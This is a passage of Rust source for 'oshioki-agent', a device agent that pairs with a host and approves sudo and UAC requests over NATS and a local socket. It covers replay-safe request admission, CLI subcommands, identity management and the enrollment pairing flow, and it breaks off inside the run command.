//! `oshioki-agent`: pairs a native device with a host and answers sudo
//! requests over NATS and a local Unix socket. NATS is optional at runtime:
//! without it the agent answers socket requests only.
//!
//! This binary is the Linux and test build of the macOS agent (#9). It uses
//! a software P-256 key and a terminal prompt. macOS adds the Secure Enclave
//! backend and a native prompt on top of the same library.

use std::{
    collections::HashMap,
    future::Future,
    io::{self, BufRead, IsTerminal as _, Write as _},
    os::unix::fs::{FileTypeExt as _, PermissionsExt as _},
    path::{Path, PathBuf},
    pin::Pin,
    sync::{Arc, Mutex as StdMutex},
    time::{Duration, Instant},
};

use anyhow::{Context as _, Result, bail};
#[cfg(feature = "unattended")]
use clap::ValueEnum;
use clap::{CommandFactory as _, Parser, Subcommand};
use futures::StreamExt as _;
use oshioki_agent::approval_view::{
    execution_details, format_editor, invocation_label, invoking_user_label,
    is_uac_shell_or_interpreter, quote_argv, runas_label, uac_application_label,
    uac_effective_signature, uac_origin_label, uac_publisher_label, windows_path_basename,
};
use oshioki_agent::{
    Identity, LoadedSettings, OpenedRequest, OpenedUacRequest, SignerKind, VerifiedSettingsBytes,
    ledger::{
        ClaimedRequest, Ledger, LocalOutcome, PendingReceipt, ReceiptOutcome, Recorder, Transport,
    },
    ledger_gate::{ApprovalReady, Gate, PendingApproval},
    parse_enrollment_url, remaining_until,
};
use oshioki_protocol::v1::request_digest;
use oshioki_protocol::{
    ALLOW_PLAINTEXT_NATS_ENV, AUTH_ENVELOPE_TYPE, ActivationV1, AliveV1, AuthDecisionV1,
    AuthEnvelopeV1, AuthRequestV1, DecisionV1, DeviceKindV1, ObservedUacTargetV1,
    OpenedAuthRequestV1, RequestEnvelopeV1, UAC_ENVELOPE_TYPE, UacDecisionV1, UacEnvelopeV1,
    UacRequestKindV1, UacRequestV1, UacSignatureStatusV1, UacTrustStateV1, allow_plaintext_nats,
    check_nats_url, escape_for_terminal, nats_url_is_tls,
};
use sha2::{Digest as _, Sha256};
use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
use tokio::sync::{Mutex, OwnedSemaphorePermit, Semaphore, mpsc, oneshot, watch};
use tracing::{info, warn};

mod cli_config;
mod direct;
mod preferences_ui;
#[path = "../../cli/terminal_logo.rs"]
mod terminal_logo;

const PAIR_TIMEOUT: Duration = Duration::from_secs(300);
/// Maximum number of request handlers, across both transports, that may be
/// waiting on a prompt or doing request work at once.
const MAX_IN_FLIGHT_REQUESTS: usize = 8;
const MAX_NETWORK_REQUESTS: usize = MAX_IN_FLIGHT_REQUESTS - 2;
const MAX_PER_HOST: usize = 4;
const NETWORK_RETRY_DELAY: Duration = Duration::from_millis(250);
/// Keep accepted request IDs for at least the complete protocol validity
/// window, while bounding memory if a publisher sends many unique IDs.
const MAX_SEEN_REQUEST_IDS: usize = 1024;
const SEEN_REQUEST_RETENTION: Duration = Duration::from_secs(
    (oshioki_protocol::MAX_REQUEST_LIFETIME_SECS + oshioki_protocol::MAX_REQUEST_ISSUANCE_SKEW_SECS)
        as u64,
);
/// A connected socket peer must deliver its complete frame promptly; without
/// this bound an idle local connection could occupy one work slot forever.
const SOCKET_FRAME_TIMEOUT: Duration = Duration::from_secs(5);

/// Shared request admission for NATS and the local socket. The semaphore
/// bounds task and prompt work; the claim map holds one claim per request
/// id, which is what keeps a replay from raising a second prompt.
#[derive(Clone)]
struct RequestAdmission {
    permits: Arc<Semaphore>,
    network: Arc<StdMutex<Vec<String>>>,
    retry_slots: Option<Arc<Semaphore>>,
    request_ids: Arc<StdMutex<HashMap<String, SeenRequest>>>,
    /// Carried here only to reach both transports. Admission never waits on
    /// it or asks it anything.
    recorder: Recorder,
    gate: Option<Arc<Gate>>,
    state_dir: Option<PathBuf>,
    settings_generation: Arc<std::sync::atomic::AtomicU64>,
}

/// What a lane produced for one claimed request.
///
/// A retry that arrives on another transport delivers this instead of
/// opening a decision of its own: one prompt and one signed answer, however
/// many transports carried the same request.
#[derive(Debug, Clone)]
enum RequestOutcome {
    Command(Box<DecisionV1>),
    Authentication(Box<AuthDecisionV1>),
    WindowsUac(Box<UacDecisionV1>),
    /// The lane finished with nothing to deliver: the prompt was skipped,
    /// dismissed, or the deadline passed while it was up. There is no answer
    /// to relay, and the claim still counts as answered, so a replay raises
    /// nothing.
    Unanswered,
}

/// One claimed request id: when it was claimed, what body claimed it, and
/// where its answer will appear.
struct SeenRequest {
    seen_at: Instant,
    /// Binds the id to the request body that claimed it. A delivery reusing
    /// a claimed id with different plaintext never attaches to this decision
    /// and never opens one of its own.
    payload_hash: [u8; 32],
    /// `None` until the owning lane answers. The channel closing while it is
    /// still `None` means the owner died without answering, and the request
    /// becomes claimable again: a request is answered at most once, but a
    /// lane that abandoned one never answered it.
    outcome: watch::Receiver<Option<Arc<RequestOutcome>>>,
    /// Whether a second transport is already waiting on this answer. The
    /// hook falls back once, so one waiter is all a genuine request needs,
    /// and a replay flood can never hold more than one extra work slot per
    /// request while the prompt is up.
    attached: bool,
}

/// The result of claiming one request id.
enum Claim {
    /// This lane owns the request: it runs the decider and reports the
    /// answer through the lease.
    Owner(RequestLease),
    /// Another lane already holds this exact request. This one waits for
    /// that answer and delivers it on its own transport.
    Attach(RequestWaiter),
    /// Answered already, or the id is claimed by a different body. There is
    /// nothing to decide and nothing to deliver.
    Duplicate,
}

/// The owning lane's handle on one claimed request.
struct RequestLease {
    _permit: OwnedSemaphorePermit,
    outcome: watch::Sender<Option<Arc<RequestOutcome>>>,
    gate: Option<Arc<Gate>>,
    approval: Option<PendingApproval>,
}

/// A delivery that arrived for a request another lane already holds.
struct RequestWaiter {
    permit: OwnedSemaphorePermit,
    request_ids: Arc<StdMutex<HashMap<String, SeenRequest>>>,
    outcome: watch::Receiver<Option<Arc<RequestOutcome>>>,
    gate: Option<Arc<Gate>>,
    state_dir: Option<PathBuf>,
    settings_generation: Arc<std::sync::atomic::AtomicU64>,
}

/// What a waiting delivery learned from the lane that owns its request.
enum Relay {
    /// The owner answered; this lane delivers exactly this.
    Answer(Arc<RequestOutcome>),
    /// The owner died without answering, so the claim is free again.
    Abandoned,
    /// The request's own deadline passed while the owner held it.
    Expired,
}

struct RequestPermit {
    permit: OwnedSemaphorePermit,
    request_ids: Arc<StdMutex<HashMap<String, SeenRequest>>>,
    recorder: Recorder,
    gate: Option<Arc<Gate>>,
    state_dir: Option<PathBuf>,
    settings_generation: Arc<std::sync::atomic::AtomicU64>,
}

// Track only live deliveries, including retries attached to an existing prompt.
struct NetworkSlot {
    hosts: Arc<StdMutex<Vec<String>>>,
    host: String,
}

impl Drop for NetworkSlot {
    fn drop(&mut self) {
        if let Ok(mut hosts) = self.hosts.lock()
            && let Some(index) = hosts.iter().position(|host| host == &self.host)
        {
            hosts.swap_remove(index);
        }
    }
}

impl RequestAdmission {
    #[cfg(test)]
    fn new() -> Self {
        Self::with_recorder(Recorder::disabled())
    }

    fn with_recorder(recorder: Recorder) -> Self {
        Self {
            permits: Arc::new(Semaphore::new(MAX_IN_FLIGHT_REQUESTS)),
            network: Arc::default(),
            retry_slots: Some(Arc::new(Semaphore::new(MAX_NETWORK_REQUESTS))),
            request_ids: Arc::new(StdMutex::new(HashMap::new())),
            recorder,
            gate: None,
            state_dir: None,
            settings_generation: Arc::new(std::sync::atomic::AtomicU64::new(0)),
        }
    }

    fn reserve_network(&self, host: &str) -> Option<(RequestPermit, NetworkSlot)> {
        // Host names are claims. Even rotating names must leave two socket slots free.
        let mut hosts = self.network.lock().ok()?;
        if host.is_empty()
            || host.len() > 255
            || hosts.len() >= MAX_NETWORK_REQUESTS
            || hosts.iter().filter(|name| name.as_str() == host).count() >= MAX_PER_HOST
        {
            return None;
        }
        let permit = self.reserve()?;
        hosts.push(host.to_owned());
        Some((
            permit,
            NetworkSlot {
                hosts: Arc::clone(&self.network),
                host: host.to_owned(),
            },
        ))
    }

    // Keep receiving other hosts while a burst clears. Retain at most six
    // bounded envelopes, each for one retry inside the hook's three-second
    // acknowledgement window. Waiting consumes no socket or network permit.
    fn defer_network(
        &self,
        subject: &str,
        payload: &[u8],
        identity: &Arc<Identity>,
        decider: &Arc<Decider>,
        nats: Option<async_nats::Client>,
    ) {
        let Some(slot) = self
            .retry_slots
            .as_ref()
            .and_then(|slots| Arc::clone(slots).try_acquire_owned().ok())
        else {
            warn!("discarding request while agent work is at capacity");
            return;
        };
        let retry = Self {
            retry_slots: None,
            ..self.clone()
        };
        let subject = subject.to_owned();
        let payload = payload.to_vec();
        let identity = Arc::clone(identity);
        let decider = Arc::clone(decider);
        let started = tokio::time::Instant::now();
        tokio::spawn(async move {
            let _slot = slot;
            tokio::time::sleep_until(started + NETWORK_RETRY_DELAY).await;
            if started.elapsed() < Duration::from_secs(1) {
                dispatch_nats_request(&subject, &payload, &identity, &decider, nats, &retry);
            }
        });
    }

    fn reserve(&self) -> Option<RequestPermit> {
        Some(RequestPermit {
            permit: Arc::clone(&self.permits).try_acquire_owned().ok()?,
            request_ids: Arc::clone(&self.request_ids),
            recorder: self.recorder.clone(),
            gate: self.gate.clone(),
            state_dir: self.state_dir.clone(),
            settings_generation: Arc::clone(&self.settings_generation),
        })
    }
}

impl RequestPermit {
    /// Claims an ID after the envelope is decoded and opened, binding the
    /// claim to the plaintext that made it.
    ///
    /// The claim is keyed on completion, not on first sight. An id nobody has
    /// answered yet belongs to its owner, and a second delivery of the same
    /// body attaches to that owner's answer rather than prompting again — the
    /// hook falls back from the socket to NATS with the same request id, and
    /// that retry must still be answerable. An id whose answer is already
    /// recorded is a duplicate for the rest of the protocol validity window,
    /// so a sequential replay cannot raise another prompt after the first
    /// ended.
    fn claim(self, request_id: &str, payload_hash: [u8; 32]) -> Claim {
        let request_ids = Arc::clone(&self.request_ids);
        let Ok(mut claimed) = request_ids.lock() else {
            return Claim::Duplicate;
        };
        let now = Instant::now();
        claimed.retain(|_, seen| now.duration_since(seen.seen_at) < SEEN_REQUEST_RETENTION);
        if let Some(seen) = claimed.get_mut(request_id) {
            if seen.payload_hash != payload_hash {
                warn!(
                    request_id = %escape_for_terminal(request_id),
                    "discarding a request that reuses a claimed id with a different body"
                );
                return Claim::Duplicate;
            }
            if seen.outcome.borrow().is_some() {
                return Claim::Duplicate;
            }
            if seen.outcome.has_changed().is_ok() {
                if seen.attached {
                    return Claim::Duplicate;
                }
                seen.attached = true;
                return Claim::Attach(RequestWaiter {
                    permit: self.permit,
                    request_ids: Arc::clone(&self.request_ids),
                    outcome: seen.outcome.clone(),
                    gate: self.gate,
                    state_dir: self.state_dir,
                    settings_generation: self.settings_generation,
                });
            }
            // The owner dropped its lease without answering. Nothing decided
            // this request, so this lane may claim it below.
        }
        if claimed.len() >= MAX_SEEN_REQUEST_IDS
            && !claimed.contains_key(request_id)
            && let Some(oldest) = claimed
                .iter()
                .min_by_key(|(_, seen)| seen.seen_at)
                .map(|(request_id, _)| request_id.clone())
        {
            claimed.remove(&oldest);
        }
        let (sender, receiver) = watch::channel(None);
        claimed.insert(
            request_id.to_owned(),
            SeenRequest {
                seen_at: now,
                payload_hash,
                outcome: receiver,
                attached: false,
            },
        );
        Claim::Owner(RequestLease {
            _permit: self.permit,
            outcome: sender,
            gate: self.gate,
            approval: None,
        })
    }
}

impl RequestLease {
    /// Registers with Ledger's approval gate when an interactive prompt will
    /// be shown. Auto-denied requests never call this, so they neither lock an
    /// open Ledger window nor stall behind an active unlock handoff.
    fn register_prompt(&mut self) {
        if self.approval.is_none() {
            self.approval = self.gate.as_ref().map(Gate::register);
        }
    }

    async fn readiness(&mut self, expires_at: i64) -> ApprovalReady {
        self.register_prompt();
        match &self.approval {
            Some(approval) => approval.ready(expires_at).await,
            None => ApprovalReady::Prompt,
        }
    }

    /// Records this lane's answer. Anything waiting on another transport
    /// delivers exactly this, and the id counts as answered from here on.
    fn answered(&self, outcome: RequestOutcome) {
        self.outcome.send_replace(Some(Arc::new(outcome)));
    }
}

impl Drop for RequestLease {
    fn drop(&mut self) {
        let unanswered = self.outcome.borrow().is_none();
        if unanswered && self.approval.as_ref().is_some_and(PendingApproval::skipped) {
            self.answered(RequestOutcome::Unanswered);
        }
    }
}

impl RequestWaiter {
    /// Waits for the owning lane's answer, bounded by this request's own
    /// deadline: a waiter never outlives the request it carries, so a prompt
    /// nobody answers cannot hold an admission slot past it.
    async fn wait(&mut self, expires_at: i64) -> Relay {
        let Some(remaining) = remaining_until(expires_at) else {
            return Relay::Expired;
        };
        let relayed = tokio::time::timeout(remaining, async {
            loop {
                let current = self.outcome.borrow_and_update().clone();
                if let Some(outcome) = current {
                    return Some(outcome);
                }
                if self.outcome.changed().await.is_err() {
                    return None;
                }
            }
        })
        .await;
        match relayed {
            Ok(Some(outcome)) => Relay::Answer(outcome),
            Ok(None) => Relay::Abandoned,
            Err(_) => Relay::Expired,
        }
    }

    /// Takes the claim over after the owning lane died without answering.
    /// The request was never decided, so deciding it here is the first
    /// answer, not a second one.
    fn reclaim(self, request_id: &str, payload_hash: [u8; 32]) -> Claim {
        RequestPermit {
            permit: self.permit,
            request_ids: self.request_ids,
            // The delivery that is reclaiming already follows its receipt.
            recorder: Recorder::disabled(),
            gate: self.gate,
            state_dir: self.state_dir,
            settings_generation: self.settings_generation,
        }
        .claim(request_id, payload_hash)
    }
}

/// The claim key for one request body: its opened plaintext, not the sealed
/// bytes, so the same request re-sealed for another transport hashes the
/// same while a different body under the same id does not.
fn payload_hash(raw: &[u8]) -> [u8; 32] {
    Sha256::digest(raw).into()
}

#[derive(Parser)]
#[command(
    name = "oshioki-agent",
    version,
    about = "Run a native Oshioki approval agent"
)]
struct Cli {
    /// Directory holding the agent identity (default: `$OSHIOKI_AGENT_STATE`,
    /// then ~/.config/oshioki).
    #[arg(long, global = true)]
    state: Option<PathBuf>,
    #[command(subcommand)]
    verb: Verb,
}

#[derive(Subcommand)]
enum Verb {
    /// Enroll this device with a host using the URL printed by `oshioki enroll`.
    Pair {
        /// Read the enrollment URL from stdin with -, or omit it for a terminal prompt.
        #[arg(value_name = "-")]
        enrollment_url: Option<String>,
        /// Label shown on the host's device list.
        #[arg(long, default_value = "my-device")]
        label: String,
        /// Where the signing key lives. Defaults to the Secure Enclave on
        /// macOS and to a software key everywhere else. Ignored when this
        /// device already has an identity, unless it disagrees with it.
        #[arg(long, value_enum)]
        signer: Option<SignerArg>,
        /// Replace an existing identity. The device gets a new fingerprint,
        /// so the host's old record for it should be revoked.
        #[arg(long)]
        force: bool,
    },
    /// Watch for sudo requests and ask for approval.
    Run {
        /// Decide every request without asking. For tests only.
        #[cfg(feature = "unattended")]
        #[arg(long, value_enum)]
        auto: Option<Auto>,
    },
    /// Open Oshioki in a local terminal.
    Ui,
    /// Print this device's fingerprint and signer.
    Show,
    /// Create a native identity.
    ///
    /// For offline pairing, `device-record` reads what `init` writes.
    Init {
        /// Where the signing key lives. Defaults to the Secure Enclave on
        /// macOS and to a software key everywhere else. Ignored when this
        /// device already has an identity, unless it disagrees with it.
        #[arg(long, value_enum)]
        signer: Option<SignerArg>,
        /// Replace an existing identity. The device gets a new fingerprint,
        /// so every record pinned for the old one should be revoked.
        #[arg(long)]
        force: bool,
    },
    /// Print a public device record.
    ///
    /// This is read-only. It does not contact NATS or the server.
    DeviceRecord {
        /// Label shown on the host's device list.
        #[arg(long)]
        label: String,
    },
    /// Configure and test the approver-side safety filter (Jev, Claude CLI, custom).
    Filter {
        #[command(subcommand)]
        command: cli_config::FilterCommand,
    },
    /// Configure interoperable session openers (Rex built-in + custom terminals/harnesses).
    Openers {
        #[command(subcommand)]
        command: cli_config::OpenersCommand,
    },
    /// Answer paired hosts directly over Tailscale, without a broker.
    Direct {
        #[command(subcommand)]
        command: direct::DirectCommand,
    },
    /// Open the Safety Filter & Session Openers preferences window (macOS) or print config paths.
    Preferences,
}

#[cfg(feature = "unattended")]
#[derive(Clone, Copy, ValueEnum)]
enum Auto {
    Approve,
    Deny,
}

/// The `--signer` choices. Not every one works on every machine: only a Mac
/// has a Secure Enclave.
#[derive(Clone, Copy, clap::ValueEnum)]
enum SignerArg {
    Software,
    Enclave,
}

/// A Mac signs with the enclave unless told otherwise, so pairing on a Mac
/// gets Touch ID with no flag to remember.
const DEFAULT_SIGNER: SignerKind = if cfg!(target_os = "macos") {
    SignerKind::Enclave
} else {
    SignerKind::Software
};

fn signer_kind(flag: Option<SignerArg>) -> SignerKind {
    match flag {
        Some(SignerArg::Software) => SignerKind::Software,
        Some(SignerArg::Enclave) => SignerKind::Enclave,
        None => DEFAULT_SIGNER,
    }
}

/// Whether `--signer` was given, so a mismatch with an existing identity can
/// be an error rather than a flag that did nothing.
fn requested_signer_kind(flag: Option<SignerArg>) -> Option<SignerKind> {
    flag.map(|flag| signer_kind(Some(flag)))
}

fn main() -> Result<()> {
    #[cfg(all(target_os = "macos", feature = "simulated-touch"))]
    oshioki_enclave::simulated_touch::prepare()?;
    let arguments = std::env::args_os().skip(1).collect::<Vec<_>>();
    if terminal_logo::is_top_level_help(&arguments) {
        terminal_logo::maybe_print_for_arguments(&arguments);
        Cli::command().print_help()?;
        return Ok(());
    }
    // Silent by default hid a day of "NATS unreachable" from the LaunchAgent
    // log; RUST_LOG still overrides.
    tracing_subscriber::fmt()
        .with_env_filter(
            tracing_subscriber::EnvFilter::try_from_default_env()
                .unwrap_or_else(|_| tracing_subscriber::EnvFilter::new("info")),
        )
        .with_writer(io::stderr)
        .init();
    let cli = Cli::parse();
    #[cfg(all(target_os = "macos", feature = "simulated-touch"))]
    if matches!(cli.verb, Verb::Pair { .. }) || std::env::var_os("NATS_URL").is_some() {
        bail!("Simulated Touch ID requires a local-only VM identity");
    }
    #[cfg(target_os = "macos")]
    if matches!(cli.verb, Verb::Run { .. } | Verb::Preferences)
        && std::env::var_os("OSHIOKI_APPROVAL_UI").as_deref() != Some("sheet".as_ref())
    {
        return oshioki_enclave::run_app(move || run_cli(cli));
    }
    run_cli(cli)
}

#[tokio::main]
async fn run_cli(cli: Cli) -> Result<()> {
    let identity_path = state_dir(cli.state)?.join("agent.json");
    #[cfg(all(target_os = "macos", feature = "simulated-touch"))]
    oshioki_enclave::simulated_touch::check_state(&identity_path)?;
    match cli.verb {
        Verb::Pair {
            enrollment_url,
            label,
            signer,
            force,
        } => {
            let url = pairing_url(
                enrollment_url,
                io::stdin().is_terminal(),
                &mut io::stdin().lock(),
            )?;
            cmd_pair(
                &identity_path,
                &url,
                &label,
                Pairing {
                    requested: requested_signer_kind(signer),
                    default: signer_kind(signer),
                    force,
                },
            )
            .await
        }
        #[cfg(feature = "unattended")]
        Verb::Run { auto } => cmd_run(&identity_path, auto).await,
        #[cfg(not(feature = "unattended"))]
        Verb::Run {} => cmd_run(&identity_path).await,
        Verb::Ui => oshioki_agent::ledger_ui::run(&identity_path),
        Verb::Show => {
            let identity = Identity::load(&identity_path)?;
            println!("{}", identity.fingerprint());
            println!("signer: {}", identity.signer_kind());
            Ok(())
        }
        Verb::DeviceRecord { label } => {
            let identity = Identity::load(&identity_path)?;
            let record = identity.device_record(&label);
            record.validate().context("device record")?;
            println!("{}", serde_json::to_string_pretty(&record)?);
            Ok(())
        }
        Verb::Init { signer, force } => {
            let identity = load_or_create(
                &identity_path,
                &Pairing {
                    requested: requested_signer_kind(signer),
                    default: signer_kind(signer),
                    force,
                },
            )?;
            println!("{}", identity.fingerprint());
            println!("signer: {}", identity.signer_kind());
            Ok(())
        }
        Verb::Filter { command } => {
            let dir = identity_path
                .parent()
                .context("identity path has no parent")?;
            cli_config::run_filter(&identity_path, dir, command).await
        }
        Verb::Openers { command } => {
            let dir = identity_path
                .parent()
                .context("identity path has no parent")?;
            cli_config::run_openers(&identity_path, dir, command).await
        }
        Verb::Direct { command } => {
            let dir = identity_path
                .parent()
                .context("identity path has no parent")?;
            direct::run(dir, command)
        }
        Verb::Preferences => {
            let dir = identity_path
                .parent()
                .context("identity path has no parent")?;
            cmd_preferences(&identity_path, dir).await
        }
    }
}

#[cfg_attr(not(target_os = "macos"), allow(clippy::unused_async))]
async fn cmd_preferences(identity_path: &Path, state_dir: &Path) -> Result<()> {
    #[cfg(target_os = "macos")]
    {
        if oshioki_enclave::app_running() {
            let identity = Identity::load(identity_path).ok().map(Arc::new);
            let floor = identity.as_ref().map_or(0, |id| {
                oshioki_agent::read_settings_generation_floor(&id.fingerprint())
            });
            let settings_generation = Arc::new(std::sync::atomic::AtomicU64::new(floor));
            oshioki_enclave::install_preferences(preferences_ui::MacPreferencesHost::new(
                state_dir.to_path_buf(),
                identity_path.to_path_buf(),
                identity,
                settings_generation,
                tokio::runtime::Handle::current(),
            ));
            oshioki_enclave::show_preferences_standalone();
            while oshioki_enclave::app_running() {
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            return Ok(());
        }
    }
    let _ = identity_path;
    println!(
        "Safety filter config: {}\nSession openers config: {}\nUse `oshioki-agent filter status` or `oshioki-agent openers list` to edit from the terminal.",
        oshioki_agent::safety_filter::SafetyFilterConfig::path(state_dir).display(),
        oshioki_agent::openers::OpenersConfig::path(state_dir).display()
    );
    Ok(())
}

fn state_dir(flag: Option<PathBuf>) -> Result<PathBuf> {
    if let Some(dir) = flag {
        return Ok(dir);
    }
    if let Some(dir) = std::env::var_os("OSHIOKI_AGENT_STATE") {
        return Ok(PathBuf::from(dir));
    }
    let home = std::env::var_os("HOME").context("HOME is not set")?;
    Ok(PathBuf::from(home).join(".config").join("oshioki"))
}

/// Loads the identity, creating one on first use. One identity serves every
/// host this device pairs with.
/// What `pair` was told about the signing key.
struct Pairing {
    /// The `--signer` value, if one was given.
    requested: Option<SignerKind>,
    /// What to create when there is no identity yet.
    default: SignerKind,
    /// Replace an existing identity rather than reuse it.
    force: bool,
}

fn load_or_create(path: &std::path::Path, pairing: &Pairing) -> Result<Identity> {
    #[cfg(target_os = "macos")]
    {
        let store = oshioki_agent::secret_store::KeychainStore::oshioki();
        load_or_create_with(path, pairing, &store)
    }
    #[cfg(not(target_os = "macos"))]
    {
        if path.exists() && !pairing.force {
            return reuse_or_complain(pairing, Identity::load(path)?);
        }
        replace_identity(path, pairing, |path, kind| {
            Identity::generate_to(path, kind)
        })
    }
}

/// The macOS pairing flow, and every platform's tests, through an explicit
/// secret store. See `oshioki_agent::Identity::load_with`.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn load_or_create_with(
    path: &std::path::Path,
    pairing: &Pairing,
    store: &dyn oshioki_agent::secret_store::SecretStore,
) -> Result<Identity> {
    if path.exists() && !pairing.force {
        // One identity serves every host this device pairs with, so an
        // existing one is reused rather than replaced. A --signer that
        // disagrees with it cannot be honoured and must not look like it was.
        let identity = Identity::load_with(path, store)?;
        return reuse_or_complain(pairing, identity);
    }
    replace_identity(path, pairing, |path, kind| {
        Identity::generate_to_with(path, kind, store)
    })
}

fn reuse_or_complain(pairing: &Pairing, identity: Identity) -> Result<Identity> {
    let existing = identity.signer_kind();
    if let Some(requested) = pairing.requested
        && requested != existing
    {
        bail!(
            "this device already has an identity with a {existing} signing key, and \
                 --signer {requested} cannot change it; drop the flag to pair this host \
                 with the existing key, or pass --force to replace the identity, which \
                 gives the device a new fingerprint and needs the host's old record \
                 revoked"
        );
    }
    info!(
        fingerprint = %identity.fingerprint(),
        signer = %existing,
        "pairing with this device's existing identity"
    );
    Ok(identity)
}

/// Replaces the identity file, cleaning up the old keychain entry first.
fn replace_identity(
    path: &std::path::Path,
    pairing: &Pairing,
    generate: impl FnOnce(&std::path::Path, SignerKind) -> Result<Identity>,
) -> Result<Identity> {
    if path.exists() {
        warn!(path=%path.display(), "replacing this device's identity");
        remove_old_secret(path);
        std::fs::remove_file(path).with_context(|| format!("remove {}", path.display()))?;
    }
    let identity = generate(path, pairing.requested.unwrap_or(pairing.default))?;
    info!(
        path = %path.display(),
        fingerprint = %identity.fingerprint(),
        signer = %identity.signer_kind(),
        "created device identity"
    );
    Ok(identity)
}

/// Removes the replaced identity's keychain entry, if the file keeps only a
/// reference. Best effort: re-pairing must not fail because stale cleanup
/// did, so failures are logged and ignored.
fn remove_old_secret(path: &std::path::Path) {
    #[cfg(target_os = "macos")]
    {
        let Ok(body) = std::fs::read(path) else {
            return;
        };
        let Ok(file): Result<serde_json::Value, _> = serde_json::from_slice(&body) else {
            return;
        };
        let Some(reference) = file.get("box_secret_ref").and_then(|value| value.as_str()) else {
            return;
        };
        let store = oshioki_agent::secret_store::KeychainStore::oshioki();
        if let Err(error) = oshioki_agent::secret_store::SecretStore::remove(&store, reference) {
            warn!(path = %path.display(), error = %format!("{error:#}"), "kept the replaced identity's keychain entry");
        }
    }
    #[cfg(not(target_os = "macos"))]
    {
        let _ = path;
    }
}

fn pairing_url(
    argument: Option<String>,
    terminal: bool,
    input: &mut impl BufRead,
) -> Result<String> {
    if let Some(url) = argument {
        if url != "-" {
            eprintln!(
                "Warning: a positional enrollment URL is visible in process arguments. Use pair - and paste it on stdin."
            );
            return Ok(url);
        }
    } else if !terminal {
        bail!("use pair - to read the enrollment URL from stdin");
    }
    if terminal {
        eprint!("Paste the enrollment URL and press Enter: ");
        io::stderr().flush()?;
    }
    let mut line = String::new();
    input.read_line(&mut line)?;
    if line.trim().is_empty() {
        bail!("missing enrollment URL on stdin");
    }
    Ok(line.trim().to_owned())
}

async fn cmd_pair(
    identity_path: &std::path::Path,
    url: &str,
    label: &str,
    pairing: Pairing,
) -> Result<()> {
    let (enrollment_id, secret) = parse_enrollment_url(url)?;
    let identity = load_or_create(identity_path, &pairing)?;
    let native = if identity.signer_kind() == SignerKind::Enclave {
        let deadline = tokio::time::Instant::now() + PAIR_TIMEOUT;
        let _prompt = oshioki_agent::prompt_lock::wait(identity_path, deadline).await?;
        identity.enrollment_submission(&enrollment_id, &secret, label)?
    } else {
        identity.enrollment_submission(&enrollment_id, &secret, label)?
    };
    let submission = match identity.signer_kind() {
        SignerKind::Software => oshioki_protocol::EnrollmentSubmissionV1::Software(native),
        SignerKind::Enclave => oshioki_protocol::EnrollmentSubmissionV1::SecureEnclave(native),
    };
    let nats = connect_nats().await?;
    let mut activations = nats
        .subscribe(format!("oshioki.enrollment.activation.{enrollment_id}"))
        .await
        .context("subscribe activation")?;
    nats.flush().await?;
    nats.publish(
        format!("oshioki.enrollment.submission.{enrollment_id}"),
        serde_json::to_vec(&submission)?.into(),
    )
    .await
    .context("publish submission")?;
    nats.flush().await?;
    let fingerprint = identity.fingerprint();
    println!(
        "Device kind: {}\nType this fingerprint on the host: {} {} {}",
        identity.device_kind(),
        &fingerprint[..4],
        &fingerprint[4..8],
        &fingerprint[8..12]
    );
    io::stdout().flush()?;
    let message = tokio::time::timeout(PAIR_TIMEOUT, activations.next())
        .await
        .context("no activation before the enrollment expired")?
        .context("activation stream closed")?;
    let activation: ActivationV1 =
        serde_json::from_slice(&message.payload).context("decode activation")?;
    if activation.enrollment_id != enrollment_id
        || activation.device.fingerprint != identity.fingerprint()
        || activation.device.kind != identity.device_kind()
    {
        bail!("activation names another device or assurance kind");
    }
    activation.device.validate().context("activated record")?;
    println!(
        "Paired: {} ({})",
        activation.device.fingerprint,
        escape_for_terminal(&activation.device.label)
    );
    Ok(())
}

#[allow(clippy::too_many_lines)]
async fn cmd_run(
    identity_path: &std::path::Path,
    #[cfg(feature = "unattended")] auto: Option<Auto>,
) -> Result<()> {
    let identity = Arc::new(Identity::load(identity_path)?);
    // Bind before subscribing so a second instance fails fast instead of
    // double-prompting behind the first one.
    let socket_path = socket_path(identity_path, std::env::var_os("OSHIOKI_AGENT_SOCKET"))?;
    let socket = bind_socket(&socket_path)?;
    info!(
        path = %socket_path.display(),
        fingerprint = %identity.fingerprint(),
        "agent socket listening"
    );
    // NATS is the network transport; the socket above is the local one. The
    // agent answers socket requests from the start and joins NATS whenever it
    // becomes reachable: after a reboot the VPN is often a minute behind.
    let mut requests = subscribe_requests(&identity).await?;
    #[cfg(feature = "unattended")]
    let auto = auto.map(|auto| match auto {
        Auto::Approve => true,
        Auto::Deny => false,
    });
    #[cfg(not(feature = "unattended"))]
    let auto: Option<bool> = None;
    // A terminal prompt with no stdin behind it answers nothing, and the hook
    // waits out its full deadline on every request. Say so and stop instead.
    // Nothing else here reads stdin, so nothing else waits on it.
    let mut stdin_closed: Pin<Box<dyn Future<Output = ()> + Send>> =
        Box::pin(std::future::pending());
    let decider = if let Some(decider) = auto
        .map(Decider::Auto)
        .or_else(|| native_decider(&identity))
    {
        decider
    } else {
        let (prompter, closed) = Prompter::from_stdin();
        stdin_closed = Box::pin(async move {
            let _ = closed.await;
        });
        Decider::Prompt(prompter)
    };
    let decider = Arc::new(decider);
    // Whatever is wrong with the Ledger, the agent runs without it.
    let ledger = identity_path.parent().and_then(Ledger::start);
    let recorder = ledger
        .as_ref()
        .map_or_else(Recorder::disabled, Ledger::recorder);
    let mut admission = RequestAdmission::with_recorder(recorder);
    admission.state_dir = identity_path.parent().map(Path::to_path_buf);
    let initial_floor = {
        let mut floor = oshioki_agent::read_settings_generation_floor(&identity.fingerprint());
        if let Some(dir) = admission.state_dir.as_deref()
            && let LoadedSettings::Verified(verified) = identity.load_verified_settings(dir, floor)
            && verified.generation > floor
        {
            floor = verified.generation;
            oshioki_agent::write_settings_generation_floor(&identity.fingerprint(), floor);
        }
        floor
    };
    admission
        .settings_generation
        .store(initial_floor, std::sync::atomic::Ordering::Release);
    #[cfg(target_os = "macos")]
    {
        admission.gate = start_ledger_views(&identity, identity_path, ledger, auto.is_some());
        if oshioki_enclave::app_running() {
            if let Some(dir) = identity_path.parent() {
                oshioki_enclave::install_preferences(preferences_ui::MacPreferencesHost::new(
                    dir.to_path_buf(),
                    identity_path.to_path_buf(),
                    Some(Arc::clone(&identity)),
                    Arc::clone(&admission.settings_generation),
                    tokio::runtime::Handle::current(),
                ));
            }
